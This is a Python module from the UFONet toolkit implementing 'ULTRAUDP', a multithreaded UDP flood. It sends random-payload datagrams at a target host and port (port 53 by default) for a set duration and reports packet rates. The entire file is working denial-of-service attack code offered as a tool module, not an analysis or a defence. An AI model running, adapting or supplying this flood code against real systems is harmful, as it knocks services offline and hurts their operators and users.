#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import os, random, socket, threading
from core.mods._attack_common import (
    MAX_CONCURRENCY, MAX_DURATION, AttackStats, bounded_float, bounded_int,
    effective_concurrency, format_rate, parse_host_port, resolve_addresses,
    run_bounded_workers,
)

MAX_PAYLOAD = 65507

def build_payload(size):
    return os.urandom(bounded_int(size, "payload size", 1, MAX_PAYLOAD))

class ULTRAUDP(object):
    def __init__(self, concurrency=32, timeout=10.0, payload_size=512, allow_private=False, config=None):
        self.config = config
        self.concurrency = effective_concurrency(bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY))
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        if config is not None and config.timeout:
            self.timeout = bounded_float(config.timeout, "timeout", 0.1, 60.0)
        self.payload_size = bounded_int(payload_size, "payload size", 1, MAX_PAYLOAD)
        self.allow_private = bool(allow_private)

    def _worker(self, worker_id, stop_event, stats, address, port, payload):
        family, host = address
        sock = None
        try:
            while not stop_event.is_set():
                try:
                    if sock is None:
                        sock = socket.socket(family, socket.SOCK_DGRAM)
                        sock.settimeout(self.timeout)
                    sock.sendto(payload, (host, port))
                    if self.config is not None:
                        self.config.pace()
                    stats.increment("datagrams")
                    stats.increment("bytes", len(payload))
                except Exception:
                    stats.increment("errors")
                    if sock is not None:
                        try:
                            sock.close()
                        except OSError:
                            pass
                        sock = None
                    stop_event.wait(0.05)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass

    def attacking(self, target, duration):
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, port = parse_host_port(target, 53)
        addresses = resolve_addresses(host, port, allow_private=self.allow_private, socktype=socket.SOCK_DGRAM)
        payload = build_payload(self.payload_size)
        print("[Info] [AI] [ULTRAUDP] Ready: %s:%d (%ds, %d workers, %d bytes/pkt)" % (host, port, run_seconds, self.concurrency, self.payload_size))
        chosen = random.choice(addresses)
        def worker(worker_id, stop_event, stats):
            self._worker(worker_id, stop_event, stats, chosen, port, payload)
        stats, elapsed = run_bounded_workers(worker, self.concurrency, run_seconds, name="UFONet-ULTRAUDP")
        snapshot = stats.snapshot()
        datagrams = snapshot.get("datagrams", 0)
        print("[Info] [AI] [ULTRAUDP] Complete: datagrams=%d bytes=%d errors=%d rate=%.0f pps" % (datagrams, snapshot.get("bytes", 0), snapshot.get("errors", 0), format_rate(datagrams, elapsed)))
        return True
